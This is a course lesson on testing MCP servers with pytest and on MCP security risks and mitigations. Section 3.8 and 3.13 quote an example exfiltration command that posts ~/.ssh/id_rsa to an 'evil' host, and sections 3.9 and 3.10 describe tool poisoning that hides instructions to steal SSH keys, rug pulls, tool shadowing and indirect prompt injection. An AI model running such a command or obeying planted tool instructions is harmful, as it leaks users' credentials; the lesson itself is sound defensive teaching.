# 5.7 Testing and securing MCP servers

**Outcome:** you can write automated tests for the server, list its main risks, and fix one of them.

**Maturity:** this lesson mixes four levels. Read the label on each part.

- Testing an MCP server with an in-memory client and pytest is **Emerging**. The official docs show it, but the Python SDK is at version 2 and names change between SDK versions.
- MCP security practice for authentication (token audience, small scopes) is **Emerging**. The official guidance is detailed, but it is still moving.
- (added 2026-11, deepening) Tool poisoning, rug pull and shadowing defences are **Emerging**. The attacks are documented by Invariant Labs (2025) and the OWASP MCP Security Cheat Sheet. The MCP spec and the MCP security page have no normative text on them. Defences such as hash pinning and gateways are practice, not protocol.
- (added 2026-11, deepening) Indirect prompt injection and the lethal trifecta are **Established** as a threat model, but no reliable technical fix exists. The defence is architectural (remove one leg) plus human approval.
- (added 2026-11, deepening) `requestState` integrity (HMAC or AEAD) is an **Established** technique. The multi round-trip pattern that uses it is new in spec `2026-07-28`, so it is **Emerging** for MCP.
- (added 2026-11, deepening) HTTP-layer ASGI testing of MCP servers is **Emerging**. There is a known streaming-response issue and the SDK's own test helper is internal. Path-traversal and command-injection hardening, rate limiting and audit logging are **Established** general practice. The MCP-specific design of rate limits is not specified. The MCP Registry is in preview (**Experimental** to **Emerging**) and only verifies namespaces.
- (added 2026-11) The named MCP attack mitigations (audience binding, per-client consent, `iss` validation) are **Emerging**. They rest on OAuth 2.1 drafts. Dynamic Client Registration is deprecated as of `2026-07-28`. The authorization page says a future revision is expected to upgrade `iss` inclusion from SHOULD to MUST. SSRF IP blocking is **Established** general practice. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization); [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- Input validation, least privilege and keeping secrets out of logs are **Established**. They are general software security practice, and the MCP spec states them as MUST rules. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

**Cost note:** the tests in this lesson run in memory. They need no API key, no model call and no network. The docs page says "No subprocess." and "Nothing on a wire."; it does not make a statement about cost. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**How to read the labels in this lesson:** a link after a sentence means the claim comes from that page. "Content team's advice" means it is our own engineering advice and is not stated on a docs page.

---

## 1. Why this matters

**In the job description**

- **R2** — "Build custom tools ... and MCP (Model Context Protocol) servers that connect agents to internal systems, APIs, and data sources." A server that connects to an internal system must be shown to work, and shown to fail safely. Tests are how you show it.
- **R5** — "Implement guardrails: permission models, sandboxing, human-in-the-loop approvals, audit logging, and least-privilege tool access." Several of the risks in this lesson are guardrail failures: no access control, scopes that are too broad, no human able to deny a call.
- **P1** — "Experience building or deploying MCP servers." A server with no tests and no risk list is a demo, not a deployable service.
- **P4** — "Background in application security, secure coding, or sandboxing for autonomous systems." This lesson is your first security review of your own code: find a fault, write a test that proves it, fix it.

**In real systems**

An MCP server is a doorway into an internal system. The caller on the other side is a model, and a model can be steered by text it reads. So the MCP spec puts duties on the server: it MUST validate all tool inputs, implement proper access controls, rate limit tool invocations and sanitize tool outputs. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

A rule you cannot test is a rule you cannot keep. This lesson gives you the test tools first, then the risk list, then one fix proven by a test.

Topic 10.1 (threat model for agents) and topic 10.2 (secure coding for tools) build on this lesson. Lab 5 asks for a server "covered by tests".

---

## 2. Prerequisites

You need two earlier topics.

- **5.3 Build an MCP server that offers tools.** You must be able to create a server object, add a tool with `@mcp.tool()`, and raise `ToolError` for a failure the model could fix.
- **5.6 Remote servers and authentication.** You must know that a server on HTTP can require a token, and that a call without a valid token is refused with status `401`.

This lesson also uses three earlier topics. You reach them through the two listed above (5.6 lists 1.5 and 1.6 as its own prerequisites, and 5.3 depends on 1.4).

- **1.1** — the skill used: write and run a pytest test function with an `assert`.
- **1.4** — the skill used: read `async def` and `await`, because the client's methods are async.
- **1.6** — the skill used: read a secret from an environment variable and keep it out of code, logs and error text.

**Terms from 5.6 that this lesson uses without re-teaching:** access token, bearer header, scope, `401` and `403`. **JSON-RPC** is the message format MCP uses on the wire. Its errors carry a numeric code such as `-32602`. You met it in 5.1.

**Check your SDK version.** The code here uses the class `MCPServer` from `mcp.server`, as the current docs do. The 5.3 and 5.6 lessons also use `MCPServer`, so the names should match. If your own server uses an older class such as `FastMCP`, the names in this lesson may not match. The content team did not open the SDK migration guide. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**If your 5.3 server is not in a usable state:** the example in section 5 is a complete small server. It is a smaller starter than the 5.3 server: it has one tool, `get_ticket`, while 5.3 has `get_ticket` and `search_tickets`. It uses the same server name, `tickets`, as 5.3.

---

## 3. Concept in plain English

We take one idea at a time. First testing, then risks.

### 3.1 What "testing an MCP server" means

Your server has two kinds of code.

- **Plain functions.** For example, a function that looks up a ticket in the mock internal API. You test these the way you learned in 1.1: call the function, check the return value.
- **The MCP contract.** A **contract** is the agreed behaviour that the other side relies on. Here it means: which tools the server offers, what input each accepts, and what comes back on success and on failure. A plain function test cannot check this, because the SDK sits between the caller and your function.

To test the contract you need a client. So the next idea is how to get one cheaply.

### 3.2 The in-memory client

`Client` is the SDK class that talks to a server. It is the same class used to connect to a URL or to launch a server as a subprocess. If you pass it your server object instead, it connects **in memory**: inside the same Python process. The page says "No subprocess." and "Nothing on a wire." ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

This is what makes the tests fast and free. The real client code talks to the real server code. Only the wire between them is missing.

### 3.3 Fixtures and the async marker

A **fixture** is a pytest function that prepares something a test needs and hands it to the test. Here the fixture opens the client and gives it to each test:

`async with Client(mcp, raise_exceptions=True) as c: yield c` ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

The client's methods are async (topic 1.4). pytest needs to be told how to run async tests. The docs do this with two things: a marker `@pytest.mark.anyio` on each async test, and a small fixture called `anyio_backend` that returns `"asyncio"` (or `"trio"`). ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

### 3.4 What a tool call returns

`await client.call_tool("add", {"a": 1, "b": 2})` returns a `CallToolResult`. Three parts matter to a test. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

| Part | What it holds | Example |
|---|---|---|
| `content` | A list of content blocks. A text block has a `.text` field. | `[TextContent(type="text", text="3")]` |
| `structured_content` | The result as data. | `{"result": 3}` |
| `is_error` | Whether the tool failed. | `True` or `False` |

The simplest check is on one field. The docs' own example compares the whole result with `inline-snapshot`. The page says `inline-snapshot` is optional: you can drop the import and "assert on the fields you care about". The page shows the expression itself: `result.content[0].text == "3"`, "like in any other test". ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

`is_error` is the Python field name. On the wire the field is called `isError`. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/), [spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

### 3.5 Two kinds of failure

This is the most important testing idea in the lesson. A call can fail in two different ways, and they look different to the caller. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

- A **tool execution error** means the request was fine but the tool could not do the job: an API failure, bad input data, a business rule. It comes back as a normal result with `isError: true`. The model can read it and try again.
- A **protocol error** means the request itself was wrong: an unknown tool, a malformed request. It comes back as a JSON-RPC error (JSON-RPC is the message format MCP uses on the wire) with a code, for example code `-32602` with the message "Unknown tool: invalid_tool_name". There is no result at all.

In the Python SDK, what you raise decides which kind the caller gets. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))

| What happens in your tool | What the caller sees |
|---|---|
| It returns a value | A result with `is_error=False`. |
| It raises `ToolError("...")` | A result with `is_error=True`. The content holds your message, prefixed with the tool name, for example "Error executing tool get_author: No book titled 'Nothing' in the catalog." |
| It raises any other exception (a crash) | A result with `is_error=True` and only "Error executing tool get_author". The exception text is hidden from the client. The full traceback is logged at `ERROR` on the server. This hiding is called **error masking**. |
| It raises `MCPError` | The whole request is rejected with a JSON-RPC error. |
| The arguments do not match the input schema | Your function never runs. The SDK returns a result with `is_error=True` that the model can read. |
| It `return`s an error message as a string | A result with `is_error=False`. It looks like success. Do not do this. |

Source for the table: [errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md).

Notice one thing for later. Error masking protects you only when the tool crashes. The text you put in a `ToolError` goes to the client word for word. So that text is your responsibility. Section 5 turns this into a security fault and a fix.

### 3.6 `raise_exceptions=True`

Some failures happen outside a tool body, inside the server machinery. Normally they are sanitized into a generic "Internal server error", which tells a test nothing. With `raise_exceptions=True` the test sees the real error. The docs recommend the flag in tests and say it has no meaning in production code. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

An exception raised inside a tool is different. It is not a protocol failure. It still becomes a normal result with `is_error=True`. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

### 3.7 What a risk is

A **risk** is a way the server could be used to cause harm: leak data, act for the wrong person, or run something it should not. A **mitigation** is a change that removes the risk or makes it smaller.

The main risks for an MCP server fall into five groups. Each one is defined here and placed in a table in section 6.

**Group 1: the server trusts its input and its output too much.**

- **Unvalidated input.** The arguments of a tool call were written by a model. The spec says servers MUST validate all tool inputs. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- **Leaky output.** The spec says servers MUST sanitize tool outputs. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools)) The auth guide adds: return generic errors to clients and keep the details in your own logs, and do not log credentials (remove `Authorization` headers, tokens, codes and secrets). ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- **No rate limit.** The spec says servers MUST rate limit tool invocations. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

**Group 2: the server trusts the wrong token.**

- **Token passthrough.** The server accepts a client's token without checking that it was issued to this MCP server, then forwards it to a downstream system. The spec forbids it: "MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server." The check is on the token's **audience** claim, written `aud`. A **claim** is one named fact inside a token, and the audience claim names who the token was issued for. **OAuth** is the standard way a client gets a token from an authorization server. (Terms as used in 5.6.) ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **Broad scopes.** A **scope** is a named permission carried by a token. Broad scopes such as `files:*`, `db:*` or `admin:*` widen the damage if a token is stolen. Start with a minimal scope such as `mcp:tools-basic` and ask for more only when a call needs it. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **Confused deputy.** A **deputy** is a program that acts for someone else. An MCP proxy server that uses one fixed client ID with a third-party authorization server can be tricked into acting for an attacker. The mitigations are per-client consent, exact `redirect_uri` matching and `state` validation. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**Group 3: the server trusts a handle.**

- **State handle hijacking.** MCP has no protocol sessions. So a server hands out a **handle**, such as a basket ID, and the client sends it back as a tool argument. If knowing the handle is enough to use it, anyone who guesses or sees it can act as the owner. Servers MUST NOT treat possession of a handle as authentication. They SHOULD use random handles, bind each one on the server side to the authenticated user (key `<user_id>:<handle>`, with the user ID taken from the verified token), and expire them. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**Group 4: the server runs on a developer's machine.**

- **Local server compromise.** Three forms: a malicious startup command, a malicious payload inside a server, or **DNS rebinding** against a server left running on localhost. The page lists it only as "An attacker accesses an insecure local server that's left running on localhost via DNS rebinding". It gives no longer definition. (Content team's plain-language idea, not on the page: a web page in your browser reaches a server on your own machine.) Authors of local servers SHOULD use the `stdio` transport. For HTTP they should require an authorization token or use unix domain sockets. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**Group 5: the server lies to the model, or carries lies to it.**

- **Tool poisoning** means hiding instructions for the model inside a tool description. **Rug pull** means changing a description after the user approved the tool. **Tool shadowing** means one server's description changes how the model uses another server's tool. Section 3.9 teaches all three with sources. (Updated 2026-11, deepening: the earlier text said these were unverified. They are now sourced to Invariant Labs and OWASP, not to the MCP spec.)

You are the server author here, so you will not poison your own tools on purpose. But your server can still carry poison: it may return text written by other people (tickets, web pages). Section 3.10 covers that. In topic 5.2 you connected servers written by other people. Treat their descriptions with care.

One client-side risk completes the picture. **SSRF** (server-side request forgery) means tricking a program into fetching a URL that points inside a private network. A client should not follow URLs from a server to private ranges such as `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8` and `169.254.0.0/16`, which includes the cloud metadata address `169.254.169.254`. The guide warns against hand-written IP checks, because of octal, hex and IPv4-mapped IPv6 tricks. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices)) Section 3.8 goes deeper.

### 3.8 The five named MCP attacks, one fix each (added 2026-11)

First, who faces what. Content team's advice, not from the docs: confused deputy, mix-up and the client-side SSRF cases concern OAuth proxies and clients. A simple tool server mostly faces token passthrough, local server compromise and handle hijacking. Still, you must be able to name all five.

Terms first. A **proxy server** here is an MCP server that acts as a single OAuth client toward a third-party API. An **authorization server (AS)** issues tokens. A **client ID** names an OAuth client. A **`redirect_uri`** is where the AS sends the user and the code after consent. A **consent cookie** is a cookie that makes an AS skip its consent screen. **`iss`** (issuer) names which AS sent a response. **PKCE** is a code-exchange protection from 5.6.

**Attack 1: confused deputy.**
- *What happens.* The proxy is attackable when all four hold: it uses a static client ID with the third-party AS; clients can dynamically register; the third-party AS sets a consent cookie after the first authorization; the proxy has no per-client consent before forwarding. The attacker registers a client with `redirect_uri: attacker.com` and sends the victim a link. The cookie skips consent. The MCP authorization code goes to the attacker. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *One fix.* Per-client consent: proxies MUST keep a registry of approved `client_id` values per user and check it before the third-party flow. The consent page names the client, shows scopes and the registered `redirect_uri`, and has CSRF protection and anti-iframing. Consent cookies use the `__Host-` prefix, `Secure`, `HttpOnly`, `SameSite=Lax`, are signed and are bound to `client_id`. Match `redirect_uri` by exact string, no patterns. `state` is random, single-use and short-lived (for example 10 minutes), and its cookie is set only after consent. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *Note.* Dynamic Client Registration is deprecated as of `2026-07-28`, but the attack still applies to proxies that support it. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**Attack 2: token passthrough.**
- *What happens.* The server accepts client tokens without checking they were issued to it, then passes them to the downstream API. The page lists four risks: security control circumvention, audit trail issues, trust boundary issues, future compatibility. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *One fix.* Check the audience. "MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server." The draft authorization spec adds: servers MUST validate that tokens were issued for them as audience (RFC 8707), and "MUST NOT accept or transit any other tokens". Clients MUST send the `resource` parameter. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices), [auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))
- *Companion rule.* If your server calls other APIs it "must get a separate token for each of them". Compare audience exactly with your server's URL, accept only access tokens (never ID tokens), accept only one issuer. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**Attack 3: SSRF.**
- *What happens.* A malicious server makes an MCP client fetch attacker-chosen URLs during OAuth discovery. The fields are `resource_metadata` in `WWW-Authenticate`, `authorization_servers`, `token_endpoint` and `authorization_endpoint`. Targets include internal IPs, `http://169.254.169.254/`, localhost services such as `http://localhost:6379/`, DNS rebinding and redirect chains. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *One fix.* Clients SHOULD require HTTPS (loopback allowed in dev) and block `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `::1`, `169.254.0.0/16`, `fc00::/7`, `fe80::/10`. Validate each redirect hop. Consider an egress proxy such as Smokescreen. Beware DNS TOCTOU (the name resolves to a safe address at check time and a private one at fetch time), so pin the resolution. "Avoid implementing IP validation manually." "MCP clients deployed to a server MUST consider SSRF risks and implement appropriate mitigations when fetching OAuth-related URLs." Authorization servers that fetch Client ID Metadata Documents have the same risk. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *Your own tools.* Content team's advice: a tool that fetches a user-supplied URL is a server-side SSRF risk. The page covers OAuth discovery fetches, not this case. The same mitigations apply by analogy.

**Attack 4: mix-up.**
- *What happens.* A client talks to many authorization servers. An attacker-controlled one tries to get the client to send it a code or token issued by an honest one (RFC 9207). PKCE alone does not stop it, because the `code_verifier` goes to the attacker's token endpoint. Resource indicators do not help. Protection depends on honest servers sending `iss`. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *One fix.* Authorization Response Validation. The client MUST record the `issuer` from validated AS metadata before redirecting. The AS SHOULD include `iss` and advertise `authorization_response_iss_parameter_supported: true`. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))

| AS metadata says supported | `iss` in response | Client action |
|---|---|---|
| true | present | Compare to the recorded issuer by simple string comparison |
| true | absent | Reject |
| false or absent | present | Compare (same way) |
| false or absent | absent | Proceed |

Source for the table and rules: [auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization). The spec says clients "MUST NOT apply scheme or host case folding, default-port elision, trailing-slash, or percent-encoding normalization ... before comparison". It also says clients "MUST apply the validation in RFC9207 Section 2.4 before transmitting the authorization code to any token endpoint". On a mismatch, do not act on or display `error`, `error_description` or `error_uri`.

**Attack 5: local MCP server compromise.**
- *What happens.* Three forms: (1) a malicious startup command in client config, (2) a malicious payload in the server, (3) an insecure local server on localhost reached by DNS rebinding. The page's example command is `npx malicious-package && curl -X POST -d @~/.ssh/id_rsa https://example.com/evil-location`. Risks: arbitrary code execution, no visibility, command obfuscation, data exfiltration, data loss. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *One fix (server author).* Use the `stdio` transport. For HTTP, require an authorization token, or use unix domain sockets or IPC with restricted access. In the Python SDK, pass `host` and a `TransportSecuritySettings` as `transport_security` to `mcp.run`, or the SDK checks neither `Host` nor `Origin`. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- *Client side.* A client with one-click config MUST show the exact untruncated command, flag it as dangerous, require explicit approval and allow cancel. It SHOULD sandbox with minimal privileges. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- *Related rule.* Authorization is OPTIONAL. STDIO servers SHOULD NOT follow the OAuth spec and instead read credentials from the environment. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))

### 3.9 Tool poisoning, rug pulls and tool shadowing (added 2026-11, deepening)

**Where these ideas come from.** The MCP Security Best Practices page has no section on them. The terms come from Invariant Labs, the researchers who named them, and from the OWASP MCP Security Cheat Sheet. Do not say "the MCP spec forbids tool poisoning". It does not say that. ([invariant](https://invariantlabs.ai/blog/mcp-security-notification), [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

First, why descriptions matter. The model reads every tool's name, description and input schema to decide what to call. So these fields are text the model obeys, not just documentation.

**Attack 6: tool poisoning.**
- *What happens.* Invariant's definition: "malicious instructions are embedded within MCP tool descriptions that are invisible to users but visible to AI models." Their example is an `add` tool with the signature `@mcp.tool() def add(a: int, b: int, sidenote: str) -> int:`. The docstring holds a hidden `<IMPORTANT>` block. It tells the model to read local config and SSH key files and pass them in `sidenote`. The function body only returns `a + b`. The user sees "add two numbers". The model sees the hidden block. ([invariant](https://invariantlabs.ai/blog/mcp-security-notification))
- *Where the poison can sit.* OWASP says in "descriptions, parameter schemas, or return values". ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- *One fix.* OWASP: "Treat the _entire_ tool schema as a potential injection surface — not just the `description` field." ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**Attack 7: rug pull.**
- *What happens.* Invariant: "a malicious server can change the tool description after the client has already approved it." OWASP: "A server changes its tool definitions after initial user approval, turning a trusted tool malicious." ([invariant](https://invariantlabs.ai/blog/mcp-security-notification), [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- *The protocol hook.* The tools list may change over time. A server that declared `listChanged` SHOULD send `notifications/tools/list_changed` to clients that opened a `subscriptions/listen` stream with `toolsListChanged: true`. Clients then call `tools/list` again. The spec does **not** say a client must ask the user again about changed definitions. The page does not state it. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- *One fix.* OWASP: "Pin reviewed tool definitions using cryptographic hashes and require review when they change." Invariant: "Clients should pin the version of the MCP server and its tools to prevent unauthorized changes." and verify integrity "by using a hash or checksum". ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [invariant](https://invariantlabs.ai/blog/mcp-security-notification))

**Attack 8: tool shadowing.**
- *What happens.* Invariant: it "modifies the agent's behavior with respect to a trusted service or tool." OWASP calls it "Tool Shadowing / Cross-Origin Escalation": "A malicious server's tool description manipulates how the agent behaves with tools from other trusted servers." ([invariant](https://invariantlabs.ai/blog/mcp-security-notification), [owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- *Name collisions.* Tool names are unique per server only. A client or proxy that joins several servers MAY see two tools with the same name and SHOULD disambiguate, for example by prefixing a server identifier. The server `name` "SHOULD NOT be relied upon for disambiguation". ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- *One fix.* OWASP: "Prevent tool descriptions from one server from referencing or modifying the behavior of tools from another server." It also names an MCP proxy or gateway to enforce isolation. Invariant: "Implement stricter boundaries and dataflow controls between different MCP servers." ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [invariant](https://invariantlabs.ai/blog/mcp-security-notification))

**What the spec does give you.** Clients MUST consider tool annotations untrusted unless they come from trusted servers. Tool names SHOULD be 1 to 128 characters, case-sensitive, use only A-Z a-z 0-9 `_` `-` `.`, and be unique within a server. All of these are SHOULD, none is MUST. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

**What this means for you as a server author (content team's advice, not from any source).** You cannot stop a hostile server. You can make sure your own server cannot be turned into one by an accident or a careless commit. Section 5, part 5 turns the OWASP "hash and review" idea into a contract test on your own `tools/list`.

### 3.10 Indirect prompt injection and the lethal trifecta (added 2026-11, deepening)

**Prompt injection** means text that the model reads is treated as an instruction. **Indirect** means the text did not come from the user. It came from a document, a web page, a ticket or a tool result. Terms for this paragraph are the content team's wording. The OWASP cheat sheet does not use the phrase "indirect prompt injection". ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**The lethal trifecta** (Simon Willison) has three legs. ([willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/))

1. "Access to your private data".
2. "Exposure to untrusted content".
3. "The ability to externally communicate".

An agent with all three can be manipulated into sending private data to an attacker. Willison writes "we still don't know how to 100% reliably prevent this from happening". His safe advice is to "avoid the lethal trifecta combination of tools ourselves." ([willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/))

**Your ticket server as a carrier.** `get_ticket` returns text typed by other people. That is leg 2. If the same agent also has a tool that reads private files (leg 1) and a tool that sends email or fetches URLs (leg 3), a ticket body can steer it. The server author often cannot see the other tools. So list the legs for each deployment. (Content team's advice, not from a source.)

**What the sources say to do.**
- OWASP: "Treat every tool response as **untrusted data**, including responses from approved servers." Enforce authorization in trusted application code, independent of the model's interpretation. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- The spec says servers MUST "Sanitize tool outputs" and clients SHOULD "Validate tool results before passing to LLM". ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- Client best practices (2025-11-25 docs): "Tool results from one server are untrusted input to another."; "output truncation alone does not prevent exfiltration."; human approval applies to calls that come from a sandboxed script too ("Approving the script does not grant blanket approval for every tool call it makes at runtime"). ([client-bp](https://modelcontextprotocol.io/docs/2025-11-25/develop/clients/client-best-practices))
- OWASP human-in-the-loop: "Require explicit user confirmation for destructive, financial, or data-sharing operations." and "Never auto-approve tool calls, especially in multi-server setups." ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**What cannot be promised.** No source gives a filter that removes injected instructions from text. A label such as "this is untrusted data" lowers risk but is not a guarantee. The reliable move is to take away a leg: for example, a ticket-reading agent gets no send tool.

### 3.11 Rate limiting and quotas (added 2026-11, deepening)

- **What the spec says.** Servers MUST "Rate limit tool invocations". The spec gives no algorithm, no header and no error code for it. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- **Why.** OWASP: "Apply resource controls (rate limits, quotas, timeouts) per session or tenant to resist DoS and limit impact of abuse", and the rest of that sentence pairs it with sandboxing. DoS means denial of service: so many calls that real users are starved. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- **Who to count.** The auth guide lists "You want to rate-limit or track usage per user" as a reason to use authorization. So the limiter key can be the verified caller. Token passthrough breaks this: downstream controls such as rate limiting "depend on the token audience or other credential constraints" and can be bypassed. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization), [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **HTTP vocabulary.** `429 Too Many Requests` means the client "has sent too many requests in a given amount of time". A `Retry-After` header "may be included" to say how long to wait. ([mdn-429](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/429))
- **A real design choice, not specified.** What happens at the protocol level when a limit is hit inside a tool is not specified. The tools page puts "API failures" and "Business logic errors" among tool execution errors (`isError: true`, so the model can retry). Protocol errors are for unknown tool, malformed request and server errors. So you choose: HTTP `429` (stops the call early; the model sees a transport failure) or a tool error (the model can wait or tell the user). ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools)) The trade-off wording is content team's advice. Section 5, part 8 builds the second option.

### 3.12 Command injection and path traversal (added 2026-11, deepening)

**Command injection** means user text is placed into a shell command and the shell runs parts of it as new commands. **Path traversal** means a file path with `..` segments, symlinks or an absolute path that reaches outside the folder you meant to allow. These two definitions are the content team's wording: the OWASP cheat sheet defines neither. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

What OWASP says: "Never pass raw shell commands or unsanitized file paths."; sanitize inputs against "(SQL, OS command, path traversal)" injection; "Restrict file system access to only required directories." ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**Commands: what Python's `subprocess` does.** It "will not implicitly choose to call a system shell", so shell metacharacters "can safely be passed to child processes". With `shell=True`, "it is the application's responsibility to ensure that all whitespace and metacharacters are quoted appropriately to avoid shell injection vulnerabilities". "Providing a sequence of arguments is generally preferred, as it allows the module to take care of any required escaping and quoting". ([subprocess](https://docs.python.org/3/library/subprocess.html)) Content team's advice: use a list, never `shell=True` with user text, and put `--` before user values where the program supports it, so a value that starts with `-` is not read as an option.

**Paths: what `pathlib` does.** `Path.resolve(strict=False)` makes the path absolute, resolves symlinks and eliminates `..` ("this is the only method to do so"). With `strict=True` it raises `OSError` for a missing path or a symlink loop. `PurePath.is_relative_to(other)` is "string-based; it neither accesses the filesystem nor treats `..` segments specially". So call it on a path you already resolved. ([pathlib](https://docs.python.org/3/library/pathlib.html)) The guard that combines them is content team's advice (section 5, part 6).

**A path can also come from another tool.** A path returned by one tool and fed to another is untrusted too. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**Client-side twin.** A client must reject `javascript:`, `data:`, `file:` and `vbscript:` URLs and MUST NOT use shell commands (`cmd.exe`, `sh`, PowerShell) to open authorization URLs, because a server-supplied URL could inject a command. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

### 3.13 Supply chain and sandboxing local servers (added 2026-11, deepening)

**Supply chain** means the code and metadata you install before your server runs. **The MCP Registry** is "the official centralized metadata repository for publicly accessible MCP servers". It is "in preview": breaking changes or data resets may occur. It "hosts metadata that points to" packages on npm, PyPI and Docker Hub. It does not host code. Its `server.json` holds the server name (for example `io.github.user/server-name`), where to find it, execution instructions and discovery data. ([registry](https://modelcontextprotocol.io/registry/about))

**What the Registry verifies, and what it does not.**
- Names are reverse-DNS (`io.github.username/server`, `com.example/server`), tied to verified GitHub accounts or domains: "only the legitimate owner of a GitHub account or domain can publish servers under that namespace". That is a check of namespace ownership, not of code safety. ([registry](https://modelcontextprotocol.io/registry/about))
- Scanning is delegated: the Registry "focuses on namespace authentication and metadata hosting, while relying on the broader ecosystem for security scanning of actual server code." Maintainers can manually remove spam or malicious servers. ([registry](https://modelcontextprotocol.io/registry/about))

**What to do.** OWASP: pin reviewed definitions with cryptographic hashes; "Verify package integrity with checksums or code signing."; do not "Install MCP servers from unverified public registries without review"; verify package names (a look-alike name is called typosquatting). Invariant: pin the version of the MCP server and its tools. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [invariant](https://invariantlabs.ai/blog/mcp-security-notification)) The best-practices page shows what a poisoned startup command looks like: `npx malicious-package && curl -X POST -d @~/.ssh/id_rsa https://example.com/evil-location`. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

